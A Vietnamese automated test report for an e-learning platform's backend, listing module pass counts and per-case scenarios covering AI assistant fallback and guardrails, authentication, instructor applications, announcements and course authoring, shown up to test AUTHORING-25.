# Bảng test case tự động — 16:53:40 17/12/2026

Jest + Supertest trên DB riêng `<DB_NAME>_test` · 581 test · **581 đạt** · 0 không đạt · 31 bộ test.
Dịch vụ ngoài được giả lập (Gemini SDK, HEAD/DELETE object storage, fetch Judge0, gửi email); sandbox isolated-vm và MySQL chạy thật.

## Tổng hợp theo phân hệ

| Mã | Phân hệ | Số test | Đạt |
|---|---|---|---|
| AI-V2 | ai-v2.test.js | 33 | 33 |
| AI | Trợ lý AI | 56 | 56 |
| ANALYTICS | analytics.test.js | 6 | 6 |
| ANNOUNCEMENT | announcement.test.js | 8 | 8 |
| APP | Đơn đăng ký giảng viên | 16 | 16 |
| AUTH | Xác thực | 17 | 17 |
| AUTHORING | authoring.test.js | 28 | 28 |
| ROLE | Phân quyền | 17 | 17 |
| BUSINESS-FLOWS | business-flows.test.js | 61 | 61 |
| COURSE-DETAIL | course-detail.test.js | 4 | 4 |
| DISCUSSION | discussion.test.js | 16 | 16 |
| ENROLLMENT | enrollment.test.js | 2 | 2 |
| EXE | Bài tập lập trình & sandbox | 41 | 41 |
| HLS | Video HLS mã hóa AES-128 | 17 | 17 |
| INSTRUCTOR-COURSE-LIFECYCLE | instructor-course-lifecycle.test.js | 7 | 7 |
| INS | Giảng viên & duyệt khóa học | 41 | 41 |
| INSTRUCTORS-LIST | instructors-list.test.js | 1 | 1 |
| LESSON-ACCESS | lesson-access.test.js | 25 | 25 |
| LESSON-VISIBILITY | lesson-visibility.test.js | 11 | 11 |
| MED | Video & tài liệu (object storage) | 30 | 30 |
| PAYMENT-ISSUES | payment-issues.test.js | 16 | 16 |
| QUIZ-DELETE | quiz-delete.test.js | 4 | 4 |
| PAY | Thanh toán & doanh thu giảng viên | 27 | 27 |
| REVIEW-REPLY | review-reply.test.js | 6 | 6 |
| SEC | Bảo mật | 36 | 36 |
| SESSIONS | sessions.test.js | 6 | 6 |
| TYPESCRIPT-EXERCISE | typescript-exercise.test.js | 7 | 7 |
| VIDEO-ACCESS | video-access.test.js | 6 | 6 |
| VIDEO-JOBS | video-jobs.test.js | 8 | 8 |
| WATCH-PROGRESS | watch-progress.test.js | 16 | 16 |
| ZALOPAY | zalopay.test.js | 12 | 12 |

## Chi tiết

| Mã TC | Phân hệ | Nhóm | Kịch bản & kết quả mong đợi | Kết quả | Thời gian (ms) |
|---|---|---|---|---|---|
| AI-V2-01 | ai-v2.test.js | Đánh chỉ mục nội dung bài học | cắt đoạn theo tiêu đề mục, giữ nguyên khối code | ✅ Đạt | 1 |
| AI-V2-02 | ai-v2.test.js | Đánh chỉ mục nội dung bài học | HTML cũ → văn bản; tách từ bỏ dấu tiếng Việt | ✅ Đạt | 0 |
| AI-V2-03 | ai-v2.test.js | Đánh chỉ mục nội dung bài học | Markdown có thẻ HTML trong code không bị coi là HTML cũ | ✅ Đạt | 0 |
| AI-V2-04 | ai-v2.test.js | Đánh chỉ mục nội dung bài học | đoạn cắt bằng phiên bản cũ của bộ cắt → cần đánh chỉ mục lại | ✅ Đạt | 7 |
| AI-V2-05 | ai-v2.test.js | Đánh chỉ mục nội dung bài học | lưu vector kèm nhãn model; nội dung không đổi thì không embed lại | ✅ Đạt | 2 |
| AI-V2-06 | ai-v2.test.js | Đánh chỉ mục nội dung bài học | embedding lỗi → vẫn lưu đoạn (chưa có vector) để tìm theo từ khóa | ✅ Đạt | 19 |
| AI-V2-07 | ai-v2.test.js | Đánh chỉ mục nền: embedding lỗi thì tự thử lại | lưu bài lúc Gemini hết quota → hẹn chạy lại, có vector mà không cần lưu lại bài | ✅ Đạt | 103 |
| AI-V2-08 | ai-v2.test.js | Vector theo từng model: Gemini + AI local (Ollama) | mỗi đoạn có vector của cả hai model; chỉ embed bù model còn thiếu | ✅ Đạt | 3 |
| AI-V2-09 | ai-v2.test.js | Vector theo từng model: Gemini + AI local (Ollama) | Gemini sập → câu hỏi được embed bằng model local, RAG vẫn có đoạn trích | ✅ Đạt | 9 |
| AI-V2-10 | ai-v2.test.js | Vector theo từng model: Gemini + AI local (Ollama) | ngưỡng điểm riêng cho từng model | ✅ Đạt | 1 |
| AI-V2-11 | ai-v2.test.js | GET /api/ai/search — tìm kiếm ngữ nghĩa | đúng bài theo nghĩa; bài đã mua có đoạn trích, khóa chưa mua chỉ có tên; bỏ bài ẩn và khóa nháp | ✅ Đạt | 7 |
| AI-V2-12 | ai-v2.test.js | GET /api/ai/search — tìm kiếm ngữ nghĩa | khóa ngừng bán (ARCHIVED): người đã mua vẫn tìm được, người chưa mua không thấy | ✅ Đạt | 11 |
| AI-V2-13 | ai-v2.test.js | GET /api/ai/search — tìm kiếm ngữ nghĩa | không embed được câu truy vấn → tìm theo từ khóa | ✅ Đạt | 12 |
| AI-V2-14 | ai-v2.test.js | GET /api/ai/search — tìm kiếm ngữ nghĩa | kiểm tra đầu vào và yêu cầu đăng nhập | ✅ Đạt | 5 |
| AI-V2-15 | ai-v2.test.js | RAG trong trợ lý học viên | đưa đoạn bài học viên được xem vào prompt và trả "bài học liên quan" | ✅ Đạt | 23 |
| AI-V2-16 | ai-v2.test.js | RAG trong trợ lý học viên | người chưa mua khóa: không có đoạn trích nào | ✅ Đạt | 11 |
| AI-V2-17 | ai-v2.test.js | RAG trong trợ lý học viên | câu bị chặn lạc đề → không gọi embedding | ✅ Đạt | 9 |
| AI-V2-18 | ai-v2.test.js | Chuỗi model: model bị ngừng (404) → chuyển model kế tiếp | 404 "no longer available" không làm hỏng cả chuỗi | ✅ Đạt | 1 |
| AI-V2-19 | ai-v2.test.js | Chuỗi model: model bị ngừng (404) → chuyển model kế tiếp | luồng trả lời bị đứt ("Incomplete JSON segment") trước khi có chữ → đổi model | ✅ Đạt | 0 |
| AI-V2-20 | ai-v2.test.js | Gemini 3.x: giới hạn phần "suy nghĩ" ngầm | gửi thinkingLevel MINIMAL (token suy nghĩ không ăn mất câu trả lời) | ✅ Đạt | 1 |
| AI-V2-21 | ai-v2.test.js | Gemini 3.x: giới hạn phần "suy nghĩ" ngầm | model từ chối tham số (400) → gọi lại không kèm, lần sau không gửi nữa | ✅ Đạt | 1 |
| AI-V2-22 | ai-v2.test.js | Lộ trình học theo kết quả quiz / bài tập | GET: lộ trình theo luật — quiz chưa đạt lên đầu, không lộ đáp án | ✅ Đạt | 104 |
| AI-V2-23 | ai-v2.test.js | Lộ trình học theo kết quả quiz / bài tập | validator chỉ nhận id có trong danh sách ứng viên; AI chọn quá ít bước thì bù bằng bước theo luật | ✅ Đạt | 8 |
| AI-V2-24 | ai-v2.test.js | Lộ trình học theo kết quả quiz / bài tập | POST: AI sắp xếp lộ trình (bỏ id bịa), lưu lại; GET trả bản AI khi dữ liệu chưa đổi | ✅ Đạt | 101 |
| AI-V2-25 | ai-v2.test.js | Lộ trình học theo kết quả quiz / bài tập | chỉ có thời gian trôi qua → lộ trình AI vẫn còn; nghỉ từ 7 ngày mới coi là thay đổi | ✅ Đạt | 30 |
| AI-V2-26 | ai-v2.test.js | Lộ trình học theo kết quả quiz / bài tập | làm lại quiz đạt → dữ liệu đổi → lộ trình AI cũ bị đánh dấu stale | ✅ Đạt | 8 |
| AI-V2-27 | ai-v2.test.js | Lộ trình học theo kết quả quiz / bài tập | trợ lý chat biết điểm yếu của học viên (weakSpots) | ✅ Đạt | 17 |
| AI-V2-28 | ai-v2.test.js | Chốt chặn lộ lời giải | chặn định nghĩa hàm cần cài đặt và đoạn trùng lời giải mẫu | ✅ Đạt | 2 |
| AI-V2-29 | ai-v2.test.js | Chốt chặn lộ lời giải | cho phép gợi ý bằng lời và trích lại code của chính học viên | ✅ Đạt | 1 |
| AI-V2-30 | ai-v2.test.js | POST /api/lessons/:id/exercise/review | chạy toàn bộ test, AI nhận xét theo dòng; prompt không có lời giải / test ẩn; lưu lại | ✅ Đạt | 22 |
| AI-V2-31 | ai-v2.test.js | POST /api/lessons/:id/exercise/review | AI cố viết lời giải cả 2 lần → nhận xét dựng từ kết quả test (blocked) | ✅ Đạt | 14 |
| AI-V2-32 | ai-v2.test.js | POST /api/lessons/:id/exercise/review | học viên đánh giá nhận xét; người khác không sửa được | ✅ Đạt | 23 |
| AI-V2-33 | ai-v2.test.js | POST /api/lessons/:id/exercise/review | chưa ghi danh → 403 | ✅ Đạt | 6 |
| AI-01 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | stream từng đoạn và trả token đã dùng | ✅ Đạt | 1 |
| AI-02 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | model chính quá tải (503) → tự chuyển model dự phòng | ✅ Đạt | 0 |
| AI-03 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | circuit breaker: model vừa quá tải bị bỏ qua ở request sau (không chờ lại) | ✅ Đạt | 1 |
| AI-04 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | lỗi mạng (fetch failed) → thử model khác | ✅ Đạt | 1 |
| AI-05 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | lỗi giữa chừng khi đã gửi chữ cho người dùng → KHÔNG đổi model (tránh câu trả lời ghép) | ✅ Đạt | 0 |
| AI-06 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | mọi model đều quá tải → OVERLOADED với thông báo thân thiện | ✅ Đạt | 1 |
| AI-07 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | lỗi không thể thử lại (400) → không đổi model | ✅ Đạt | 8 |
| AI-08 | Trợ lý AI | Lớp LLM — chịu lỗi nhà cung cấp | generateJson: JSON hỏng lần đầu → gọi lại; hỏng mãi → BAD_OUTPUT | ✅ Đạt | 1 |
| AI-09 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | ollama: chỉ gọi model local, stream từng đoạn, gửi system + lịch sử đúng thứ tự | ✅ Đạt | 4 |
| AI-10 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | auto: Gemini quá tải hết chuỗi → tự chuyển sang AI local; request sau bỏ qua Gemini (circuit breaker) | ✅ Đạt | 1 |
| AI-11 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | auto: key Gemini sai (400 API_KEY_INVALID) → vẫn chuyển sang AI local | ✅ Đạt | 0 |
| AI-12 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | auto không có GEMINI_API_KEY → vẫn chạy bằng AI local (isConfigured = true) | ✅ Đạt | 0 |
| AI-13 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | model local chưa pull (404) → thử model local kế tiếp | ✅ Đạt | 2 |
| AI-14 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | Ollama chưa chạy (ECONNREFUSED) → NETWORK, HTTP 503 | ✅ Đạt | 1 |
| AI-15 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | lỗi giữa stream sau khi đã gửi chữ → KHÔNG chuyển model | ✅ Đạt | 0 |
| AI-16 | Trợ lý AI | AI local (Ollama) — LLM_PROVIDER=ollama \| auto | generateJson qua Ollama: schema kiểu Gemini → JSON Schema trong `format` | ✅ Đạt | 2 |
| AI-17 | Trợ lý AI | Prompt trợ lý — grounding & guardrails | catalog chỉ gồm khóa PUBLISHED; prompt có câu từ chối cố định và khóa học viên đã mua | ✅ Đạt | 2 |
| AI-18 | Trợ lý AI | Prompt trợ lý — grounding & guardrails | mô tả khóa học do giảng viên viết không thoát được khỏi <catalog> để chen chỉ thị | ✅ Đạt | 0 |
| AI-19 | Trợ lý AI | Prompt trợ lý — grounding & guardrails | chỉ giữ khóa học có thật — slug AI bịa ra bị loại | ✅ Đạt | 1 |
| AI-20 | Trợ lý AI | Prompt trợ lý — grounding & guardrails | isPlainOffTopicTask: chặn giải toán / dịch thuật thuần túy, không chặn câu có dính lập trình | ✅ Đạt | 5 |
| AI-21 | Trợ lý AI | Prompt trợ lý — grounding & guardrails | findCourses: nhận cả [[slug]] thiếu tiền tố và tên khóa viết nguyên văn — vẫn chỉ khóa có thật, theo thứ tự xuất hiện | ✅ Đạt | 1 |
| AI-22 | Trợ lý AI | POST /api/ai/chat — SSE | giải toán / dịch thuật thuần túy → từ chối ngay, KHÔNG gọi AI; câu có lập trình vẫn gọi AI | ✅ Đạt | 37 |
| AI-23 | Trợ lý AI | POST /api/ai/chat — SSE | khách chưa đăng nhập → 401 | ✅ Đạt | 2 |
| AI-24 | Trợ lý AI | POST /api/ai/chat — SSE | tin nhắn rỗng → 400 | ✅ Đạt | 3 |
| AI-25 | Trợ lý AI | POST /api/ai/chat — SSE | tin nhắn quá 1000 ký tự → 400 | ✅ Đạt | 3 |
| AI-26 | Trợ lý AI | POST /api/ai/chat — SSE | chưa cấu hình API key → 503 | ✅ Đạt | 3 |
| AI-27 | Trợ lý AI | POST /api/ai/chat — SSE | stream meta → delta → done; done chỉ chứa khóa học có thật; lưu cả 2 tin nhắn | ✅ Đạt | 8 |
| AI-28 | Trợ lý AI | POST /api/ai/chat — SSE | hỏi tiếp trong cùng hội thoại → gửi kèm lịch sử cho AI | ✅ Đạt | 7 |
| AI-29 | Trợ lý AI | POST /api/ai/chat — SSE | lịch sử hội thoại: chỉ chủ sở hữu xem / xóa được | ✅ Đạt | 26 |
| AI-30 | Trợ lý AI | POST /api/ai/chat — SSE | AI lỗi → event error với thông báo thân thiện, vẫn kết thúc stream | ✅ Đạt | 13 |
| AI-31 | Trợ lý AI | POST /api/ai/chat — SSE | "Thử lại" sau khi lỗi dùng lại câu hỏi đã lưu, bỏ câu trả lời dở; câu đã trả lời xong thì vẫn ghi lượt mới | ✅ Đạt | 24 |
| AI-32 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | chưa ghi danh khóa → 403 khi hỏi kèm lessonId; bài không tồn tại → 403 | ✅ Đạt | 9 |
| AI-33 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | học viên đã ghi danh: prompt có nội dung bài + đề bài tập, KHÔNG có lời giải; hỏi tiếp vẫn giữ ngữ cảnh | ✅ Đạt | 30 |
| AI-34 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | trợ lý bài học từ chối nhầm khi xin lời giải → server thay bằng câu hướng dẫn tự làm (lưu DB + done.content) | ✅ Đạt | 38 |
| AI-35 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | đang giữ câu trả lời về bài chưa mở mà AI lỗi → không lưu phần chưa lọc | ✅ Đạt | 17 |
| AI-36 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | hỏi không kèm lessonId → không có khối bài học | ✅ Đạt | 10 |
| AI-37 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | giảng viên sở hữu khóa hỏi được về bài của mình (xem trước khóa) | ✅ Đạt | 14 |
| AI-38 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | đánh giá câu trả lời: chỉ chủ hội thoại, chỉ tin nhắn của trợ lý, giá trị 1 / -1 / null | ✅ Đạt | 88 |
| AI-39 | Trợ lý AI | Trợ lý theo ngữ cảnh bài học, đánh giá câu trả lời, đổi tên hội thoại | đổi tên hội thoại: chuẩn hóa khoảng trắng, chặn rỗng / quá dài / người khác | ✅ Đạt | 37 |
| AI-40 | Trợ lý AI | POST /api/ai/guest/chat — khách hỏi thử | không cần đăng nhập, không ghi DB; lịch sử gửi kèm được làm sạch; giới hạn lượt theo IP | ✅ Đạt | 14 |
| AI-41 | Trợ lý AI | POST /api/ai/guest/chat — khách hỏi thử | lịch sử dài bị cắt còn tối đa 6 tin và ~4000 ký tự | ✅ Đạt | 1 |
| AI-42 | Trợ lý AI | GET /api/admin/ai-stats — thống kê trợ lý cho admin | chỉ admin xem được; số câu hỏi, đánh giá và câu bị chê đều lấy từ dữ liệu thật | ✅ Đạt | 19 |
| AI-43 | Trợ lý AI | POST /api/instructor/ai/chat — trợ lý giảng viên | chỉ giảng viên dùng được (học viên → 403, khách → 401) | ✅ Đạt | 7 |
| AI-44 | Trợ lý AI | POST /api/instructor/ai/chat — trợ lý giảng viên | prompt chứa khóa của chính giảng viên (kèm lý do bị từ chối), không lộ khóa người khác | ✅ Đạt | 11 |
| AI-45 | Trợ lý AI | POST /api/instructor/ai/chat — trợ lý giảng viên | lịch sử tách riêng: hội thoại giảng viên không hiện / không mở được ở trợ lý học viên và ngược lại | ✅ Đạt | 38 |
| AI-46 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | giảng viên khác → 404; tham số sai → 400 | ✅ Đạt | 15 |
| AI-47 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | loại câu sai luật (một đáp án nhưng 2 đáp án đúng), trả bản nháp — không lưu DB | ✅ Đạt | 8 |
| AI-48 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | AI trả rác liên tục → 502 | ✅ Đạt | 4 |
| AI-49 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | prompt chỉ nhận nội dung bài học dạng text (bỏ thẻ HTML / script) | ✅ Đạt | 0 |
| AI-50 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | nội dung Markdown: giữ nguyên code có < > (vòng lặp, generic, JSX) và xuống dòng | ✅ Đạt | 0 |
| AI-51 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | nội dung bài đưa vào prompt không đóng được thẻ dữ liệu | ✅ Đạt | 11 |
| AI-52 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | viết lại: AI nhận đủ bài dài; bài quá dài → 400, không cắt bớt âm thầm | ✅ Đạt | 12 |
| AI-53 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | xáo trộn đáp án (LLM hay đặt đáp án đúng ở đầu) | ✅ Đạt | 1 |
| AI-54 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | AI soạn nội dung bài học: trả bản nháp Markdown (bỏ khối bọc ngoài), không lưu DB | ✅ Đạt | 4 |
| AI-55 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | AI soạn nội dung: giảng viên khác → 404; độ dài lạ / dàn ý quá dài → 400; AI trả quá ngắn → 502 | ✅ Đạt | 19 |
| AI-56 | Trợ lý AI | AI sinh câu hỏi quiz cho giảng viên | validator giữ đúng số câu yêu cầu | ✅ Đạt | 0 |
| ANALYTICS-01 | analytics.test.js | GET /api/instructor/courses/:id/analytics | tổng quan: số học viên, tiến độ, hoàn thành khóa | ✅ Đạt | 1 |
| ANALYTICS-02 | analytics.test.js | GET /api/instructor/courses/:id/analytics | theo bài: tỷ lệ hoàn thành, bỏ dở; không có bài đã ẩn | ✅ Đạt | 0 |
| ANALYTICS-03 | analytics.test.js | GET /api/instructor/courses/:id/analytics | điểm rơi rụng và bài bị bỏ dở | ✅ Đạt | 1 |
| ANALYTICS-04 | analytics.test.js | GET /api/instructor/courses/:id/analytics | câu quiz hay sai + phương án sai phổ biến (chỉ tính học viên) | ✅ Đạt | 0 |
| ANALYTICS-05 | analytics.test.js | Quyền truy cập | giảng viên khác → 404; học viên → 403; admin xem được | ✅ Đạt | 14 |
| ANALYTICS-06 | analytics.test.js | Quyền truy cập | khóa chưa có học viên → số 0, không lỗi | ✅ Đạt | 8 |
| ANNOUNCEMENT-01 | announcement.test.js | Giảng viên gửi thông báo | học viên của khóa nhận được, người ngoài và tài khoản bị khóa thì không | ✅ Đạt | 718 |
| ANNOUNCEMENT-02 | announcement.test.js | Giảng viên gửi thông báo | chỉ chủ khóa gửi / xem / xóa được; học viên bị chặn | ✅ Đạt | 1032 |
| ANNOUNCEMENT-03 | announcement.test.js | Giảng viên gửi thông báo | khóa chưa xuất bản, khóa chưa có học viên, nội dung trống → từ chối và không lưu gì | ✅ Đạt | 801 |
| ANNOUNCEMENT-04 | announcement.test.js | Giảng viên gửi thông báo | tối đa 3 tin / 24 giờ / khóa, xóa rồi gửi lại cũng không lách được | ✅ Đạt | 740 |
| ANNOUNCEMENT-05 | announcement.test.js | Giảng viên gửi thông báo | xóa thông báo → biến mất ở danh sách và ở chuông của học viên | ✅ Đạt | 750 |
| ANNOUNCEMENT-06 | announcement.test.js | Tự báo bài mới | gộp các bài mới thành một tin, chỉ báo một lần | ✅ Đạt | 700 |
| ANNOUNCEMENT-07 | announcement.test.js | Tự báo bài mới | chưa báo khi bài vừa tạo, còn trống, đang mã hóa video, đang ẩn hoặc khóa chưa xuất bản | ✅ Đạt | 665 |
| ANNOUNCEMENT-08 | announcement.test.js | Tự báo bài mới | người mua sau khi bài được đăng không bị báo "bài mới" | ✅ Đạt | 668 |
| APP-01 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | khách chưa đăng nhập → 401 | ✅ Đạt | 5 |
| APP-02 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | giới thiệu quá ngắn → 400 | ✅ Đạt | 13 |
| APP-03 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | thiếu chuyên môn → 400 | ✅ Đạt | 5 |
| APP-04 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | link không phải http(s) → 400 | ✅ Đạt | 5 |
| APP-05 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | link sai định dạng → 400 | ✅ Đạt | 5 |
| APP-06 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | nộp đơn → PENDING, admin được báo; không nộp được đơn thứ 2 khi đang chờ | ✅ Đạt | 22 |
| APP-07 | Đơn đăng ký giảng viên | Học viên nộp đơn làm giảng viên | giảng viên / admin không nộp đơn → 409 | ✅ Đạt | 9 |
| APP-08 | Đơn đăng ký giảng viên | Admin duyệt đơn | duyệt → role INSTRUCTOR, chép headline/bio sang hồ sơ, người nộp được báo; vào được khu giảng viên | ✅ Đạt | 25 |
| APP-09 | Đơn đăng ký giảng viên | Admin duyệt đơn | refresh token cấp access token mới mang role INSTRUCTOR (không cần đăng nhập lại) | ✅ Đạt | 30 |
| APP-10 | Đơn đăng ký giảng viên | Admin duyệt đơn | từ chối bắt buộc có lý do; người nộp thấy lý do và nộp lại được | ✅ Đạt | 26 |
| APP-11 | Đơn đăng ký giảng viên | Admin duyệt đơn | duyệt 2 lần / duyệt đơn đã từ chối → 409 | ✅ Đạt | 19 |
| APP-12 | Đơn đăng ký giảng viên | Admin duyệt đơn | danh sách + số đơn chờ; chỉ admin | ✅ Đạt | 10 |
| APP-13 | Đơn đăng ký giảng viên | CV đính kèm (PDF) | nộp kèm CV → lưu vào bucket riêng, giữ tên tiếng Việt, API không trả object key | ✅ Đạt | 34 |
| APP-14 | Đơn đăng ký giảng viên | CV đính kèm (PDF) | không phải PDF (đổi đuôi) → 400; quá 5 MB → 400; đều không tải lên | ✅ Đạt | 26 |
| APP-15 | Đơn đăng ký giảng viên | CV đính kèm (PDF) | storage hỏng → 503 và chưa tạo đơn | ✅ Đạt | 12 |
| APP-16 | Đơn đăng ký giảng viên | CV đính kèm (PDF) | bị từ chối rồi nộp lại: keepCv giữ CV cũ, không gửi thì đơn mới không có CV | ✅ Đạt | 39 |
| AUTH-01 | Xác thực | GET /health | trả về ok | ✅ Đạt | 2 |
| AUTH-02 | Xác thực | POST /api/auth/register | tạo tài khoản mới với role USER | ✅ Đạt | 206 |
| AUTH-03 | Xác thực | POST /api/auth/register | lưu mật khẩu dạng hash bcrypt, không lưu plaintext | ✅ Đạt | 1 |
| AUTH-04 | Xác thực | POST /api/auth/register | từ chối email đã tồn tại (409) | ✅ Đạt | 2 |
| AUTH-05 | Xác thực | POST /api/auth/register | từ chối khi thiếu thông tin (400) | ✅ Đạt | 2 |
| AUTH-06 | Xác thực | POST /api/auth/login | đăng nhập đúng trả về token và thông tin user | ✅ Đạt | 18 |
| AUTH-07 | Xác thực | POST /api/auth/login | không phân biệt hoa thường của email | ✅ Đạt | 7 |
| AUTH-08 | Xác thực | POST /api/auth/login | sai mật khẩu → 401 | ✅ Đạt | 5 |
| AUTH-09 | Xác thực | POST /api/auth/login | email không tồn tại → 401 với cùng thông báo (không lộ email nào có thật) | ✅ Đạt | 7 |
| AUTH-10 | Xác thực | POST /api/auth/login | tài khoản bị khóa → 403 | ✅ Đạt | 4 |
| AUTH-11 | Xác thực | GET /api/auth/me | có token hợp lệ → trả về user | ✅ Đạt | 5 |
| AUTH-12 | Xác thực | GET /api/auth/me | không có token → 401 | ✅ Đạt | 4 |
| AUTH-13 | Xác thực | GET /api/auth/me | token bị sửa → 401 | ✅ Đạt | 5 |
| AUTH-14 | Xác thực | POST /api/auth/refresh & logout | refresh token hợp lệ → cấp access token mới | ✅ Đạt | 10 |
| AUTH-15 | Xác thực | POST /api/auth/refresh & logout | access token không dùng thay refresh token được (khác secret) | ✅ Đạt | 4 |
| AUTH-16 | Xác thực | POST /api/auth/refresh & logout | sau khi logout, refresh token bị thu hồi | ✅ Đạt | 12 |
| AUTH-17 | Xác thực | POST /api/auth/refresh & logout | user bị khóa sau khi đăng nhập không refresh được | ✅ Đạt | 10 |
| AUTHORING-01 | authoring.test.js | Phần học qua /api/instructor | thêm, đổi tên, sắp xếp; danh sách bài học trả đúng thứ tự phần | ✅ Đạt | 848 |
| AUTHORING-02 | authoring.test.js | Phần học qua /api/instructor | xóa phần: bài học còn nguyên, chuyển về không thuộc phần nào | ✅ Đạt | 724 |
| AUTHORING-03 | authoring.test.js | Phần học qua /api/instructor | dữ liệu sai → 400: tên trống / quá dài, danh sách sắp xếp thiếu phần hoặc lẫn phần của khóa khác | ✅ Đạt | 746 |
| AUTHORING-04 | authoring.test.js | Phần học qua /api/admin | thêm, đổi tên, sắp xếp; danh sách bài học trả đúng thứ tự phần | ✅ Đạt | 741 |
| AUTHORING-05 | authoring.test.js | Phần học qua /api/admin | xóa phần: bài học còn nguyên, chuyển về không thuộc phần nào | ✅ Đạt | 726 |
| AUTHORING-06 | authoring.test.js | Phần học qua /api/admin | dữ liệu sai → 400: tên trống / quá dài, danh sách sắp xếp thiếu phần hoặc lẫn phần của khóa khác | ✅ Đạt | 725 |
| AUTHORING-07 | authoring.test.js | Phần học — quyền | giảng viên khác → 404, khóa chờ duyệt → 409, học viên → 403 | ✅ Đạt | 799 |
| AUTHORING-08 | authoring.test.js | Phần học — quyền | admin gán bài vào phần của khóa khác → 400 | ✅ Đạt | 723 |
| AUTHORING-09 | authoring.test.js | Bài mới của khóa đang bán | tạo ra ở trạng thái ẩn, không làm tụt tiến độ; khóa nháp thì hiện ngay như trước | ✅ Đạt | 742 |
| AUTHORING-10 | authoring.test.js | Bài mới của khóa đang bán | hiện bài: trống hoặc video chưa sẵn sàng → 409; có nội dung → được và ghi shown_at | ✅ Đạt | 780 |
| AUTHORING-11 | authoring.test.js | Bài mới của khóa đang bán | chỉ có tài liệu PDF cũng tính là có nội dung: hiện được và gửi duyệt được | ✅ Đạt | 807 |
| AUTHORING-12 | authoring.test.js | Bài mới của khóa đang bán | chỉ có quiz có câu hỏi cũng tính là có nội dung: hiện được và gửi duyệt được | ✅ Đạt | 711 |
| AUTHORING-13 | authoring.test.js | Bài mới của khóa đang bán | chỉ có bài tập cũng tính là có nội dung: hiện được và gửi duyệt được | ✅ Đạt | 688 |
| AUTHORING-14 | authoring.test.js | Bài mới của khóa đang bán | báo bài mới tính từ lúc hiện: chờ đủ thời gian, và báo cả người ghi danh sau khi bài được tạo | ✅ Đạt | 813 |
| AUTHORING-15 | authoring.test.js | Gửi duyệt / duyệt: video phải sẵn sàng | bài có video PROCESSING → không gửi duyệt và không duyệt được, nêu tên bài | ✅ Đạt | 669 |
| AUTHORING-16 | authoring.test.js | Gửi duyệt / duyệt: video phải sẵn sàng | bài có video FAILED → không gửi duyệt và không duyệt được, nêu tên bài | ✅ Đạt | 652 |
| AUTHORING-17 | authoring.test.js | Gửi duyệt / duyệt: video phải sẵn sàng | bài ẩn không chặn việc gửi duyệt | ✅ Đạt | 662 |
| AUTHORING-18 | authoring.test.js | Admin duyệt đúng bản đã xem | khóa được rút lại, sửa rồi gửi lại trong lúc admin đang xem → 409 cho cả duyệt lẫn từ chối | ✅ Đạt | 679 |
| AUTHORING-19 | authoring.test.js | Admin đổi trạng thái khóa học | khóa đang chờ duyệt chỉ qua duyệt / từ chối; không đặt tay trạng thái Chờ duyệt / Bị từ chối | ✅ Đạt | 687 |
| AUTHORING-20 | authoring.test.js | Admin đổi trạng thái khóa học | giảng viên sở hữu được báo mỗi lần trạng thái thật sự đổi | ✅ Đạt | 700 |
| AUTHORING-21 | authoring.test.js | Admin đổi trạng thái khóa học | xuất bản tay cũng theo luật nội dung; sửa thông tin khóa đang bán thì không bị chặn | ✅ Đạt | 665 |
| AUTHORING-22 | authoring.test.js | Admin đổi trạng thái khóa học | khóa không tồn tại → 404 | ✅ Đạt | 677 |
| AUTHORING-23 | authoring.test.js | Báo admin khi giảng viên sửa khóa đang bán | nhiều lần sửa chỉ còn một thông báo chưa đọc, dẫn tới đúng khóa | ✅ Đạt | 820 |
| AUTHORING-24 | authoring.test.js | Báo admin khi giảng viên sửa khóa đang bán | không báo: khóa nháp, admin tự sửa, yêu cầu lỗi, bài đang ẩn; hiện bài ẩn thì báo | ✅ Đạt | 1114 |
| AUTHORING-25 | authoring.test.js | Giảng viên trên khóa học & tài khoản | đổi tên trong hồ sơ → tên trên mọi khóa của người đó đổi theo, khóa người khác giữ nguyên | ✅ Đạt | 723 |
